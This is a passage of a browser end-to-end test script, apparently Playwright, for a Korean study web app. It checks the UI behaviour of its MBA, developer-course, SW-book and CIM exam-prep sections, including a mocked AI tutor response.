      await p.fill('[data-ans="0"]', "매출보다 현금 흐름을 먼저 봐요"); await p.click('[data-model="0"]'); await sleep(100);
      const model = await p.evaluate(() => !document.querySelector('[data-model-t="0"]').hidden);
      await p.click("#mb-case-done"); await p.waitForSelector("#mb-case-undo", { timeout: 5000 }).catch(() => {});
      const kd = await p.evaluate(() => ({ undo: !!document.querySelector("#mb-case-undo"), over: document.documentElement.scrollWidth > innerWidth + 1 }));
      ok(k0.q >= 3 && k0.table && k0.ai && nudge && model && kd.undo && !kd.over && !errs.length, `${tv} · 경영 케이스 — 질문 ${k0.q} · 데이터 표 ${k0.table} · 빈 답이면 먼저 쓰라고 ${nudge} · 쓰고 나면 모범 답안 ${model} · 끝 기록 ${kd.undo} · AI 코치 ${k0.ai} · 가로 넘침 ${kd.over}${errs.length ? " — " + errs[0] : ""}`);
      errs = [];
      const d1 = doc.problems.filter((x) => x.day === doc.problems[0].day), pn = d1.find((x) => x.type === "number"), pc = d1.find((x) => x.type === "choice");
      await hop(`#/mba/accounting/practice/${doc.problems[0].day}`, ".mb-prob", 500);
      const n0 = await p.evaluate(() => document.querySelectorAll(".mb-prob").length);
      let numOk = true, chOk = true;
      if (pn) { const li = `.mb-prob[data-pid="${pn.id}"]`; await p.fill(`${li} input`, Number(pn.answer).toLocaleString("en-US")); await p.click(`${li} button[type=submit]`); await sleep(250); numOk = await p.evaluate((s) => !!document.querySelector(`${s} .mb-in.right`) && !!document.querySelector(`${s} .mb-solve li`), li); }
      if (pc) { const li = `.mb-prob[data-pid="${pc.id}"]`, wrong = pc.answer === 0 ? 1 : 0; await p.click(`${li} .mb-choice[data-ci="${wrong}"]`); await sleep(250); chOk = await p.evaluate((s) => !!document.querySelector(`${s} .mb-choice.wrong`) && !!document.querySelector(`${s} .mb-choice.right`) && !document.querySelector(`${s} .mb-prob-r`).hidden, li); }
      const sc = await p.evaluate(() => ({ t: document.querySelector("#mb-score")?.textContent || "", over: document.documentElement.scrollWidth > innerWidth + 1 }));
      ok(n0 === d1.length && (pn || pc) && numOk && chOk && /맞힘/.test(sc.t) && !sc.over && !errs.length, `${tv} · 경영 연습문제 — ${n0}문제 · 숫자 채점(쉼표 써도) ${numOk} · 틀린 고르기 풀이 ${chOk} · "${sc.t}" · 가로 넘침 ${sc.over}${errs.length ? " — " + errs[0] : ""}`);
      errs = [];
      await hop("#/mba/today", ".mb-tsteps", 600);
      const td = await p.evaluate(() => ({ steps: document.querySelectorAll(".mb-tsteps li").length, recall: !!document.querySelector("#mb-recall-t"), fresh: document.querySelectorAll(".mb-nexts a.mb-it").length, over: document.documentElement.scrollWidth > innerWidth + 1 }));
      ok(td.steps === 5 && td.recall && td.fresh >= 3 && !td.over && !errs.length, `${tv} · 경영 오늘 — 순서 ${td.steps} · 떠올리기 ${td.recall} · 새 카드 · 문제 ${td.fresh} · 가로 넘침 ${td.over}${errs.length ? " — " + errs[0] : ""}`);
      errs = [];
      await hop("#/mba/company", ".mb-stepbox", 500);
      const t0 = await p.evaluate(() => document.querySelector("#mb-tax dd.acc")?.textContent || "");
      await p.click('[data-dense="1"]'); await sleep(150);
      const t1 = await p.evaluate(() => document.querySelector("#mb-tax dd.acc")?.textContent || "");
      await p.click('.mb-step[data-i="8"]'); await sleep(150);
      const st = await p.evaluate(() => ({ h: document.querySelector(".mb-stepbox h2")?.textContent || "", n: document.querySelectorAll(".mb-step").length, over: document.documentElement.scrollWidth > innerWidth + 1 }));
      ok(t0 === "135,000원" && t1 === "405,000원" && /사업자/.test(st.h) && st.n === 12 && !st.over && !errs.length, `${tv} · 회사 세우기 — 세금 ${t0} → 과밀 ${t1} · 단계 ${st.n}칸 · 8번 "${st.h}" · 가로 넘침 ${st.over}${errs.length ? " — " + errs[0] : ""}`);
      errs = [];
      await hop("#/mba/words", "#mb-q", 500);
      const w0 = await p.evaluate(() => document.querySelectorAll(".mb-term").length);
      await p.fill("#mb-q", "EBITDA"); await sleep(150);
      const w1 = await p.evaluate(() => document.querySelectorAll(".mb-term").length);
      ok(w0 >= 100 && w1 >= 1 && w1 < w0 && !errs.length, `${tv} · 경영 용어 — 전체 ${w0} · 'EBITDA' 찾기 ${w1}${errs.length ? " — " + errs[0] : ""}`);
    }

    });
    // ---------- ⑬-2 개발 흐름 마이크로디그리 — 3D 흐름 지도 · 현황판 · 한 주 · 카드 · 사례 · 회의실 · 오늘 · 문서 지도 (2026-10-15) ----------
    await sec("devflow", async () => {
    {
      errs = [];
      await go("#/sw/dev", 2500);
      // 과정 목차 3D 깊이 길 (2026-10-21): 캔버스 하나 + 장마다 점 12개 + ↓ 키로 다음 장 · 위에 작은 '오늘 할 일'
      await p.evaluate(() => { try { localStorage.removeItem("sw-list:toc"); } catch {} }); await go("#/sw/dev", 3000);
      await p.locator(".dp-c").first().focus().catch(() => {}); await p.keyboard.press("ArrowDown"); await sleep(1100);
      const d3 = await p.evaluate(() => ({ canvas: document.querySelectorAll(".host-dev canvas.dp-c").length, dots: document.querySelectorAll(".dp-dots button").length, cur: [...document.querySelectorAll(".dp-dots button")].findIndex((b) => b.classList.contains("on")), today: !!document.querySelector(".dp-head a, .dp-head .dv-btn"), over: document.documentElement.scrollWidth > innerWidth + 1 }));
      ok(d3.canvas === 1 && d3.dots === 12 && d3.cur >= 1 && d3.today && !d3.over && !errs.length, `${tv} · 개발 목차 3D — 캔버스 ${d3.canvas} · 장 점 ${d3.dots} · ↓ 뒤 ${d3.cur + 1}번째 · 오늘 할 일 ${d3.today} · 가로 넘침 ${d3.over}${errs.length ? " — " + errs[0] : ""}`);
      // 목록으로 보기 = 예전 종이 목차: 오늘 할 일 하나 + 목차 12장(지금 장 하나 표시) + 하루 순서 · 학습 설계 · 하루 시간
      await p.evaluate(() => { try { localStorage.setItem("sw-list:toc", "1"); } catch {} }); errs = []; await go("#/sw/dev", 2500);
      const dh = await p.evaluate(() => ({ dock: !!document.querySelector('[data-nav="dev"]'), today: /오늘/.test(document.querySelector(".toc-today .dv-btn")?.textContent || ""), now: document.querySelectorAll(".toc-list .dv-mod.now").length, canvas: document.querySelectorAll(".host-dev canvas").length,
        plan: document.querySelectorAll(".dv-plan li").length, why: document.querySelectorAll(".dv-why .dv-panel").length, mods: document.querySelectorAll(".toc-list .dv-mod").length, over: document.documentElement.scrollWidth > innerWidth + 1 }));
      await p.click('.dv [data-min="60"]').catch(() => {}); await sleep(250);
      const d60 = await p.evaluate(() => /60분/.test(document.querySelector("#dv-today-h")?.textContent || "") && document.querySelector('[data-min="60"]')?.getAttribute("aria-pressed") === "true");
      await p.click('.dv [data-min="45"]').catch(() => {});
      await p.evaluate(() => { try { localStorage.removeItem("sw-list:toc"); } catch {} });
      ok(dh.dock && dh.today && dh.now === 1 && dh.canvas === 0 && dh.plan === 5 && dh.why === 6 && dh.mods === 12 && d60 && !dh.over && !errs.length, `${tv} · 개발 목차 — 독 ${dh.dock} · 오늘 할 일 ${dh.today} · 지금 장 ${dh.now} · 3D 캔버스 ${dh.canvas} · 순서 ${dh.plan} · 학습 설계 ${dh.why} · 장 ${dh.mods} · 60분 ${d60} · 가로 넘침 ${dh.over}${errs.length ? " — " + errs[0] : ""}`);
      const di = await (await ctx.request.get(BASE + "/dev/index.json")).json(), sm = di.modules.find((m) => m.id === "security");
      const sd = await (await ctx.request.get(BASE + "/dev/security.json")).json();
      errs = [];
      await hop("#/sw/dev/security", ".dv-days", 600);
      const wk = await p.evaluate(() => ({ no: document.querySelector(".dv-week-no")?.textContent, days: document.querySelectorAll(".dv-day").length, rows: document.querySelectorAll('.dv-panel a.dv-row[href*="/c"]:not([href*="/case/"])').length, story: !!document.querySelector(".dv-paper h2"), over: document.documentElement.scrollWidth > innerWidth + 1 }));
      await p.click('.dv-day[data-day="4"]'); await sleep(150);
      const wk5 = await p.evaluate(() => document.querySelector('.dv-day[data-day="4"]')?.getAttribute("aria-pressed") === "true");
      ok(wk.no === "07" && wk.days === 5 && wk.rows === 4 && wk.story && wk5 && !wk.over && !errs.length, `${tv} · 개발 한 주 — ${wk.no} · ${wk.days}일 · 그날 카드 ${wk.rows} · 두런 장면 ${wk.story} · 5일째로 ${wk5} · 가로 넘침 ${wk.over}${errs.length ? " — " + errs[0] : ""}`);
      errs = [];
      await hop("#/sw/dev/security/c09", "#dv-read h1", 700);
      const cd = await p.evaluate(() => ({ code: /kauth\.kakao\.com/.test(document.querySelector(".dv-code")?.textContent || ""), src: document.querySelectorAll(".dv-src a").length, ai: !!document.querySelector("#bk-ai .ppc-form"), over: document.documentElement.scrollWidth > innerWidth + 1 }));
      await p.click("#dv-recall-b"); await p.click(".dv-qz .dv-opt").catch(() => {}); await sleep(150);
      const cd2 = await p.evaluate(() => ({ ans: !document.querySelector("#dv-recall-a").hidden, why: !document.querySelector(".dv-qz .dv-why")?.hidden }));
      ok(cd.code && cd.src >= 1 && cd.ai && cd2.ans && cd2.why && !cd.over && !errs.length, `${tv} · 개발 카드 — 카카오 주소 코드 ${cd.code} · 출처 ${cd.src} · AI ${cd.ai} · 떠올리기 답 ${cd2.ans} · 퀴즈 해설 ${cd2.why} · 가로 넘침 ${cd.over}${errs.length ? " — " + errs[0] : ""}`);
      errs = [];
      await hop(`#/sw/dev/security/case/${sm.cases[0].id}`, ".dv-tl", 600);
      await p.click("[data-show='0']"); await sleep(100);
      const cs = await p.evaluate(() => ({ tl: document.querySelectorAll(".dv-tl li").length, q: document.querySelectorAll(".dv-q").length, a: !document.querySelector('[data-a="0"]').hidden, over: document.documentElement.scrollWidth > innerWidth + 1 }));
      ok(cs.tl >= 4 && cs.q >= 3 && cs.a && !cs.over && !errs.length, `${tv} · 개발 사례 — 타임라인 ${cs.tl} · 질문 ${cs.q} · 해설 ${cs.a} · 가로 넘침 ${cs.over}${errs.length ? " — " + errs[0] : ""}`);
      errs = [];
      const pd = sd.problems[0].day;
      await hop(`#/sw/dev/security/practice/${pd}`, ".dv-mopt", 600);
      await p.click("[data-p] .dv-mopt"); await sleep(200);
      const mt = await p.evaluate(() => ({ n: document.querySelectorAll("[data-p]").length, ex: !document.querySelector("[data-p] [data-ex]").hidden, pick: !!document.querySelector("[data-p] .dv-mopt.pick"), over: document.documentElement.scrollWidth > innerWidth + 1 }));
      ok(mt.n === sd.problems.filter((x) => x.day === pd).length && mt.ex && mt.pick && !mt.over && !errs.length, `${tv} · 개발 회의실 — ${mt.n}장면 · 해설 ${mt.ex} · 정답 표시 ${mt.pick} · 가로 넘침 ${mt.over}${errs.length ? " — " + errs[0] : ""}`);
      errs = [];
      await hop("#/sw/dev/today", ".dv-plan-in", 600);
      const td = await p.evaluate(() => ({ sec: document.querySelectorAll(".dv-wrap > section.dv-panel").length, fresh: document.querySelectorAll('section a.dv-row[href*="/c"]').length, over: document.documentElement.scrollWidth > innerWidth + 1 }));
      ok(td.sec === 5 && td.fresh >= 3 && !td.over && !errs.length, `${tv} · 개발 오늘 — 단계 ${td.sec} · 새 카드 ${td.fresh} · 가로 넘침 ${td.over}${errs.length ? " — " + errs[0] : ""}`);
      errs = [];
      await hop("#/sw/dev/docs", ".dv-lane", 600);
      await p.click('.dv-doc[data-k="erd"]'); await sleep(150);
      const dc = await p.evaluate(() => ({ docs: document.querySelectorAll(".dv-doc").length, erd: document.querySelectorAll(".dv-ent").length, map: document.querySelectorAll(".dv-tbl tbody tr").length, over: document.documentElement.scrollWidth > innerWidth + 1 }));
      ok(dc.docs === 11 && dc.erd === 5 && dc.map >= 8 && !dc.over && !errs.length, `${tv} · 개발 문서 지도 — 문서 ${dc.docs} · ERD 표 ${dc.erd} · 대응표 ${dc.map} · 가로 넘침 ${dc.over}${errs.length ? " — " + errs[0] : ""}`);
      errs = [];
      await hop("#/sw/dev/ask/security", "#dv-ask .ppc", 600);
      const ak = await p.evaluate(() => ({ tabs: document.querySelectorAll(".dv-nav a").length, cur: document.querySelector('.dv-nav a[aria-current="page"]')?.textContent, mods: document.querySelectorAll(".dv-askmods a").length, on: document.querySelector('.dv-askmods a[aria-current="page"]')?.getAttribute("href"), input: !!document.querySelector("#dv-ask textarea, #dv-ask input"), over: document.documentElement.scrollWidth > innerWidth + 1 }));
      await hop("#/sw/dev/security", ".dv-days", 400);
      const wkAsk = await p.evaluate(() => !!document.querySelector('a[href="#/sw/dev/ask/security"]'));
      ok(ak.tabs === 4 && ak.cur === "AI 질문" && ak.mods === 12 && ak.on === "#/sw/dev/ask/security" && ak.input && wkAsk && !ak.over && !errs.length, `${tv} · 개발 AI 질문 — 탭 ${ak.tabs} (${ak.cur}) · 주 고르기 ${ak.mods} · 지금 ${ak.on} · 입력칸 ${ak.input} · 주 화면에서 바로 가기 ${wkAsk} · 가로 넘침 ${ak.over}${errs.length ? " — " + errs[0] : ""}`);
      await ctx.request.fetch(BASE + "/api/dev/done", { method: "PUT", headers: H, data: { module: "security", item: sd.problems.find((x) => x.day === pd).id, kind: "problem", done: false } }).catch(() => {});
    }

    });
    // ---------- ⑬-3 SW 과정 — 책 두 권 · 옛 #/dev 주소 · VG 목차 · 카드 속 설명 그림(단계 · 끌기 · 영상) · 밤 · 튜터 크기 · 그림 모아 보기 · Dock 으로 돌아오면 보던 곳 그대로 (2026-10-20) ----------
    await sec("sw", async () => {
    {
      errs = [];
      await go("#/sw", 3000);
      // 첫 화면 3D: 책 네 권 = 점 네 개 · 캔버스 하나 · 패널에 지금 책 이름
      const s3 = await p.evaluate(() => ({ canvas: document.querySelectorAll(".host-dev canvas.dp-c").length, dots: document.querySelectorAll(".dp-dots button").length, title: document.querySelector(".dp-panel .dp-t")?.textContent || "" }));
      ok(s3.canvas === 1 && s3.dots === 4 && !!s3.title && !errs.length, `${tv} · SW 첫 화면 3D — 캔버스 ${s3.canvas} · 책 점 ${s3.dots} · 지금 책 ${s3.title}${errs.length ? " — " + errs[0] : ""}`);
      await p.evaluate(() => { try { localStorage.setItem("sw-list:home", "1"); localStorage.setItem("sw-list:toc", "1"); } catch {} }); errs = []; await go("#/sw", 2200);
      const sw = await p.evaluate(() => ({ books: [...document.querySelectorAll(".sw-book .sw-cover")].map((a) => a.getAttribute("href")), canvas: document.querySelectorAll(".host-dev canvas").length, theme: document.querySelector(".dv")?.dataset.swTheme, over: document.documentElement.scrollWidth > innerWidth + 1 }));
      await hop("#/dev/security", ".dv-days", 600);
      const old = await p.evaluate(() => !!document.querySelector('a[href="#/sw/dev/ask/security"]'));
      await hop("#/sw/vg", ".toc-list .dv-mod", 600);
      const vg = await p.evaluate(() => ({ mods: document.querySelectorAll(".toc-list .dv-mod").length, nav: document.querySelectorAll(".dv-nav a").length, figs: !!document.querySelector('.toc-figlink[href="#/sw/vg/figs"]'), over: document.documentElement.scrollWidth > innerWidth + 1 }));
      await p.evaluate(() => { try { localStorage.removeItem("sw-list:home"); localStorage.removeItem("sw-list:toc"); } catch {} });
      ok(sw.books.join() === "#/sw/vg,#/sw/dev,#/sw/onto,#/sw/aip" && sw.canvas === 0 && sw.theme === "paper" && !sw.over && old && vg.mods === 8 && vg.nav === 3 && vg.figs && !vg.over && !errs.length,
        `${tv} · SW 과정 (목록) — 책 ${sw.books.length} · 3D 캔버스 ${sw.canvas} · 바탕 ${sw.theme} · 옛 주소 ${old} · VG 장 ${vg.mods} · 메뉴 ${vg.nav} · 그림 모아 보기 ${vg.figs}${errs.length ? " — " + errs[0] : ""}`);

      // 카드 속 설명 그림 — '그림 1-n' · 다음 단계면 설명이 바뀌고 · B 끝점을 끌면 계산이 바뀌고 · 영상은 그 자리에서
      errs = [];
      await hop("#/sw/vg/vg-embeddings/c06", "#dv-read .fig-slot", 700);
      await p.locator("#dv-read .fig-slot").first().scrollIntoViewIfNeeded(); await p.waitForSelector("#dv-read .fig .fig-cap-t", { timeout: 8000 }).catch(() => {}); await sleep(600);
      const figNow = () => p.evaluate(() => ({ no: (document.querySelector("#dv-read .fig-no")?.textContent || "").trim(), cap: document.querySelector("#dv-read .fig-cap-t")?.textContent || "", step: document.querySelector("#dv-read .fig-step")?.textContent || "", read: document.querySelector("#dv-read .fig-read")?.textContent || "" }));
      const f0 = await figNow();
      await p.click("#dv-read .fig [data-next]"); await sleep(1100);
      const f1 = await figNow();
      const hb = await p.locator("#dv-read .fig svg circle[role=slider]").nth(1).boundingBox();
      if (hb) { await p.mouse.move(hb.x + hb.width / 2, hb.y + hb.height / 2); await p.mouse.down(); await p.mouse.move(hb.x - 50, hb.y + 40, { steps: 8 }); await p.mouse.up(); await sleep(300); }
      const f2 = await figNow();
      await p.click("#dv-read .fig .fig-vbtn"); await sleep(600);
      const vid = await p.evaluate(() => document.querySelector("#dv-read .fig .fig-vbox iframe")?.getAttribute("src") || "");
      const mine = errs.filter((e) => !/youtube|ytimg|googlevideo|doubleclick|google|ERR_BLOCKED|Permissions-Policy|third-party/i.test(e));
      ok(/^그림 1-\d+$/.test(f0.no) && f0.step === "1 / 6" && f1.step === "2 / 6" && f1.cap && f1.cap !== f0.cap && /cos θ/.test(f0.read) && f2.read !== f1.read && /youtube-nocookie\.com\/embed\//.test(vid) && !mine.length,
        `${tv} · 카드 속 그림 — ${f0.no} · 단계 ${f0.step} → ${f1.step} · 끌면 계산 바뀜 ${f2.read !== f1.read} · 영상 ${!!vid}${mine.length ? " — " + mine[0] : ""}`);

      // 밤 — 누르면 차분한 어둠, 새로 고침해도 그대로, 다시 누르면 종이
      errs = [];
      await p.click(".dv-top [data-night]"); await sleep(300);
      const n1 = await p.evaluate(() => ({ t: document.querySelector(".dv")?.dataset.swTheme, ls: localStorage.getItem("sw-theme"), pressed: document.querySelector(".dv-top [data-night]")?.getAttribute("aria-pressed"), bg: getComputedStyle(document.querySelector(".main")).backgroundColor }));
      await p.reload(); await p.waitForSelector("#dv-read h1", { timeout: 8000 }).catch(() => {}); await sleep(900);
      const n2 = await p.evaluate(() => document.querySelector(".dv")?.dataset.swTheme);
      await p.click(".dv-top [data-night]"); await sleep(300);
      const n3 = await p.evaluate(() => ({ t: document.querySelector(".dv")?.dataset.swTheme, bg: getComputedStyle(document.querySelector(".main")).backgroundColor }));
      ok(n1.t === "night" && n1.ls === "night" && n1.pressed === "true" && n1.bg === "rgb(22, 23, 25)" && n2 === "night" && n3.t === "paper" && n3.bg === "rgb(243, 240, 232)" && !errs.length,
        `${tv} · 밤 — 누르면 ${n1.t} (${n1.bg}) · 새로 고침 ${n2} · 다시 누르면 ${n3.t} (${n3.bg})${errs.length ? " — " + errs[0] : ""}`);

      // AI 튜터 크기 — 작게 · 보통 · 크게 (컴퓨터는 너비, 폰은 높이) · 접기 · 고른 크기 기억
      errs = [];
      await p.evaluate(() => localStorage.removeItem("sw-ai-size"));
      await p.click("#bk-ai-open"); await sleep(400);
      const box = () => p.evaluate(() => { const r = document.querySelector("#bk-ai").getBoundingClientRect(); return { w: Math.round(r.width), h: Math.round(r.height) }; });
      const t0 = await box(); await p.click('#bk-ai [data-sz="l"]'); await sleep(300);
      const t1 = await box(); await p.click('#bk-ai [data-sz="s"]'); await sleep(300);
      const t2 = await box();
      const k = tv === "폰" ? "h" : "w", grows = t1[k] > t0[k] && t2[k] < t0[k];
      await p.click("#bk-ai [data-tut-x]"); await sleep(200);
      const kept = await p.evaluate(() => document.querySelector("#bk-ai").hidden && JSON.parse(localStorage.getItem("sw-ai-size") || "{}").k === "s");
      ok(grows && kept && !errs.length, `${tv} · 튜터 크기 — 보통 ${t0[k]} → 크게 ${t1[k]} → 작게 ${t2[k]} · 접기 · 기억 ${kept}${errs.length ? " — " + errs[0] : ""}`);

      // 그림 모아 보기 — 장 순서대로, 그림마다 그 카드로 가는 길
      errs = [];
      await hop("#/sw/vg/figs", ".figs .fig-slot", 600);
      await p.waitForSelector(".figs .fig .fig-cap-t", { timeout: 8000 }).catch(() => {}); await sleep(400);
      const gl = await p.evaluate(() => ({ slots: document.querySelectorAll(".figs .fig-slot").length, mods: document.querySelectorAll(".figs-mod").length, first: (document.querySelector(".figs .fig-no")?.textContent || "").trim(), go: document.querySelector(".figs-go a")?.getAttribute("href") || "", over: document.documentElement.scrollWidth > innerWidth + 1 }));
      ok(gl.slots >= 2 && gl.mods >= 1 && /^그림 1-\d+$/.test(gl.first) && /^#\/sw\/vg\/vg-embeddings\/c\d+$/.test(gl.go) && !gl.over && !errs.length, `${tv} · 그림 모아 보기 — 그림 ${gl.slots} · 장 ${gl.mods} · 첫 그림 ${gl.first} · 카드로 ${gl.go}${errs.length ? " — " + errs[0] : ""}`);

      // 보던 곳 그대로 — 카드를 읽다 Plan 에 갔다가 Code Flow 를 누르면 그 카드 · 그 스크롤로, 한 번 더 누르면 과정 목차로
      errs = [];
      await hop("#/sw/vg/vg-embeddings/c06", "#dv-read h1", 900);
      await p.evaluate(() => document.querySelector("#main").scrollTo(0, 700)); await sleep(500);
      await dockGo("calendar"); await sleep(1300);
      const away = await p.evaluate(() => location.hash);
      await dockGo("dev"); await sleep(2000);
      const back = await p.evaluate(() => ({ hash: location.hash, top: Math.round(document.querySelector("#main").scrollTop) }));
      await dockGo("dev"); await sleep(900);
      const up = await p.evaluate(() => location.hash);
      ok(/^#\/calendar\//.test(away) && back.hash === "#/sw/vg/vg-embeddings/c06" && Math.abs(back.top - 700) < 40 && up === "#/sw/vg" && !errs.length,
        `${tv} · 보던 곳 그대로 — Plan(${away}) 갔다 Code Flow → ${back.hash} · 스크롤 ${back.top} · 한 번 더 누르면 ${up}${errs.length ? " — " + errs[0] : ""}`);
      await p.evaluate(() => { localStorage.removeItem("trio-dock-last"); localStorage.removeItem("sw-ai-size"); localStorage.setItem("sw-theme", "paper"); });
    }

    });
    // ---------- ⑲ CIM 투자자산운용사 (미니멀, 2026-10-22) — 처음 안내 한 번 · 오늘(D-day · 4단계 · 버튼 하나) · 오늘 공부(읽기 → 문제 → 새로 고침 이어서) · 공부(목록 · 한 장씩 · 그림) · 시험(네 줄 · 문제 저장 · 모의고사 · 숫자) · 옛 주소 · AI 패널(문맥 · 크기) · Dock 기억 ----------
    await sec("cim", async () => {
    {
      errs = [];
      const over = () => p.evaluate(() => document.documentElement.scrollWidth > innerWidth + 1 || document.querySelector("#main").scrollWidth > document.querySelector("#main").clientWidth + 1);
      const head = () => p.evaluate(() => document.querySelector(".c-shead span")?.textContent || "");
      await go("#/", 1800);
      const tip = await p.evaluate(() => document.querySelector('a.rail-btn[data-nav="cim"]')?.dataset.tip || "");
      await dockGo("cim"); await p.waitForSelector(".c-today", { timeout: 10000 }).catch(() => {}); await sleep(600);
      const intro = await p.evaluate(() => !document.querySelector("#c-intro")?.hidden);
      await p.click("[data-inext]"); await p.click("[data-inext]"); await p.click("[data-inext]"); await sleep(200);
      const d0 = await p.evaluate(() => ({ h: location.hash, closed: document.querySelector("#c-intro").hidden, pick: !!document.querySelector("#c-exam"), steps: document.querySelectorAll(".c-steps > div").length, subj: document.querySelectorAll(".c-subj > div").length, go: document.querySelector("#c-start")?.textContent || "", tabs: document.querySelectorAll(".c-tabbar a").length }));
      const exam = new Date(Date.now() + 9 * 3600e3 + 9 * 864e5).toISOString().slice(0, 10);
      await p.fill("#c-exam", exam); await sleep(500);
      const dd = await p.evaluate(() => document.querySelector(".c-dday .v")?.textContent);
      await p.reload(); await settle(2200);
      const intro2 = await p.evaluate(() => !document.querySelector("#c-intro")?.hidden);
      ok(tip === "CIM" && d0.h === "#/cim" && intro && d0.closed && !intro2 && d0.pick && dd === "D-9" && d0.steps === 4 && d0.subj === 3 && /오늘 공부 시작/.test(d0.go) && d0.tabs === 3 && !(await over()) && !errs.length, `${tv} · CIM 오늘 — Dock '${tip}' · 안내 ${intro}→다시 안 뜸 ${!intro2} · 시험일 → ${dd} · 4단계 ${d0.steps} · 과목 ${d0.subj} · 탭 ${d0.tabs}${errs.length ? " — " + errs[0] : ""}`);
      // 오늘 공부: 읽기 카드를 넘기면 문제로, 문제를 몇 개 풀고 새로 고침해도 같은 자리
      errs = [];
      await p.click("#c-start"); await p.waitForSelector(".c-kp", { timeout: 15000 }).catch(() => {}); await sleep(400);
      const h1 = await head(), tabOff = await p.evaluate(() => getComputedStyle(document.querySelector(".c-tabbar")).display === "none");
      let read = 0; while (!(await p.$(".c-opt")) && read < 70) { await p.keyboard.press("ArrowRight"); read++; await sleep(200); }
      for (let i = 0; i < 2; i++) { await p.keyboard.press("1"); await sleep(150); await p.keyboard.press("Enter"); await sleep(200); }
      await p.keyboard.press("2"); await until(async () => Object.keys((await (await ctx.request.get(BASE + "/api/apps/cim/state", { headers: H })).json()).data?.ans || {}).length === 3 && (await head()) === "2 문제 · 3 / 20", 5000);
      const h2 = await head();
      await p.reload(); await p.waitForSelector(".c-opt", { timeout: 15000 }).catch(() => {}); await sleep(600);
      const h3 = await head(), kept = await p.evaluate(() => !!document.querySelector(".c-opt.right"));
      const sv = await (await ctx.request.get(BASE + "/api/apps/cim/state", { headers: H })).json();
      ok(/^1 읽기 · 1 \/ \d+$/.test(h1) && tabOff && read >= 4 && h2 === "2 문제 · 3 / 20" && h3 === h2 && kept && Object.keys(sv.data.ans).length === 3 && Object.keys(sv.data.read).length === read && sv.data.today.step === 1 && !(await over()) && !errs.length, `${tv} · CIM 오늘 공부 — "${h1}" · 카드 ${read}장 넘김 → "${h2}" · 새로 고침 → "${h3}" (답 그대로 ${kept}) · 서버 답 ${Object.keys(sv.data.ans).length} · 읽음 ${Object.keys(sv.data.read).length}${errs.length ? " — " + errs[0] : ""}`);
      // AI 패널: 문제 화면에서 열면 지금 문제 · 내 답이 같이 가요 (답은 받지 않고 요청만 봐요)
      errs = [];
      let asked = null;
      await p.route("**/api/apps/cim/ask", (rt) => { asked = JSON.parse(rt.request().postData() || "{}"); rt.fulfill({ status: 200, contentType: "text/event-stream", body: `data: ${JSON.stringify({ type: "delta", text: "**쉽게** 말하면" })}\n\ndata: ${JSON.stringify({ type: "end", text: "**쉽게** 말하면 이래요 [1].", sources: [{ n: 1, type: "cim", id: "s3c6-13", title: "근거 카드", path: "CIM > 3과목 6장", href: "#/cim/study/s3c6/13", cited: true }, { n: 2, type: "cim", id: "s3c6-12", title: "안 쓴 카드", path: "CIM", href: "#/cim/study/s3c6/12", cited: false }] })}\n\n` }); });
      await p.click(".c-v [data-ai-open]"); await sleep(300);
      const chips = await p.$$eval("#c-ai [data-ppc-quick]", (e) => e.map((x) => x.textContent));
      await p.click("#c-ai [data-ppc-quick]"); await sleep(600);
      const ans = await p.evaluate(() => document.querySelector("#c-ai .ppc-msg.assistant strong")?.textContent || "");
      // 근거: 답 속 [1] 은 카드로 가는 링크, 아래 칩은 실제로 단 근거(cited)만
      const cite = await p.evaluate(() => ({ link: document.querySelector("#c-ai a.ppc-cite")?.getAttribute("href") || "", chips: [...document.querySelectorAll("#c-ai .ppc-src .ppc-src-c")].map((x) => x.getAttribute("href")) }));
      let sized = true;
      if (w > 760) { await p.click('[data-sz="s"]'); await sleep(300); sized = (await p.$eval("#c-ai", (e) => Math.round(e.getBoundingClientRect().width))) === 340; await p.click('[data-sz="m"]'); }
      await p.click("#c-ai [data-tut-x]"); await p.unroute("**/api/apps/cim/ask");
      ok(asked?.context?.kind === "quiz" && /^s\dc\d+-\d+$/.test(asked.context.key || "") && asked.context.options?.length === 4 && Number.isInteger(asked.context.picked) && chips.length === 2 && ans === "쉽게" && cite.link === "#/cim/study/s3c6/13" && cite.chips.join() === "#/cim/study/s3c6/13" && sized && !errs.length, `${tv} · CIM AI 패널 — 빠른 질문 [${chips.join(" · ")}] · 문맥 ${asked?.context?.kind} (${asked?.context?.key}) · 내 답 ${asked?.context?.picked} · 굵게 "${ans}" · 근거 [1]→${cite.link} · 칩 ${cite.chips.join(",")} · 크기 ${sized}${errs.length ? " — " + errs[0] : ""}`);
      // 공부: 목록 19장 → 장 → 카드 한 장씩(그림 · 왜 이 공식) → 목차로 이동
      errs = [];
      await hop("#/cim/study", ".c-list .c-row", 300);
      const rows = await p.$$eval(".c-list .c-row", (e) => e.length), nowB = await p.$$eval(".c-row.now", (e) => e.length);
      await hop("#/cim/study/s3c6/13", "#k-s3c6-13", 600);
      const card = await p.evaluate(() => ({ why: !!document.querySelector(".c-why"), fig: document.querySelectorAll(".c-fig .cf-svg").length, tip: !!document.querySelector(".c-box.tip") }));
      await p.click("[data-next]"); await sleep(500);
      const hn = await p.evaluate(() => location.hash);
      await p.click("[data-toc]"); await sleep(200); await p.click('#c-toc [data-j="0"]'); await sleep(500);
      const ht = await p.evaluate(() => location.hash);
      ok(rows === 19 && nowB >= 1 && card.why && card.fig === 1 && card.tip && hn === "#/cim/study/s3c6/14" && ht === "#/cim/study/s3c6/1" && !(await over()) && !errs.length, `${tv} · CIM 공부 — ${rows}장 · 오늘 ${nowB} · 카드 13 왜 이 공식 ${card.why} · 그림 ${card.fig} · 다음 → ${hn} · 목차 → ${ht}${errs.length ? " — " + errs[0] : ""}`);
      // 교재 순서 · 쉽게 보기 · 빠른 질문 바로 답 · 글자 단위 스트림 (2026-10-26)
      {
        errs = [];
        const shotE = (n) => p.screenshot({ path: `${process.env.SHOTS || "/tmp"}/cim-easy-${n}-${w}.png` }).catch(() => {});
        const so = (await (await ctx.request.get(BASE + "/api/apps/cim/state", { headers: H })).json()).data;
        const tc = so.today?.cards || [], book = [...Array(32)].map((_, i) => `s1c1-${i + 1}`).concat([...Array(28)].map((_, i) => `s1c2-${i + 1}`)), bookOk = tc.length >= 6 && tc.join() === book.slice(0, tc.length).join(), nextK = book[tc.length] || "", qOk = (so.today?.qs || []).every((id) => tc.includes(id.split("-").slice(0, 2).join("-")));
        await hop("#/cim/study", ".c-cont", 300);
        const cont = await p.$eval(".c-cont", (e) => e.getAttribute("href")).catch(() => "");
        await hop("#/cim", ".c-today", 400); await shotE("today");
        const pgs = await p.$eval(".c-pgs", (e) => e.textContent).catch(() => "");
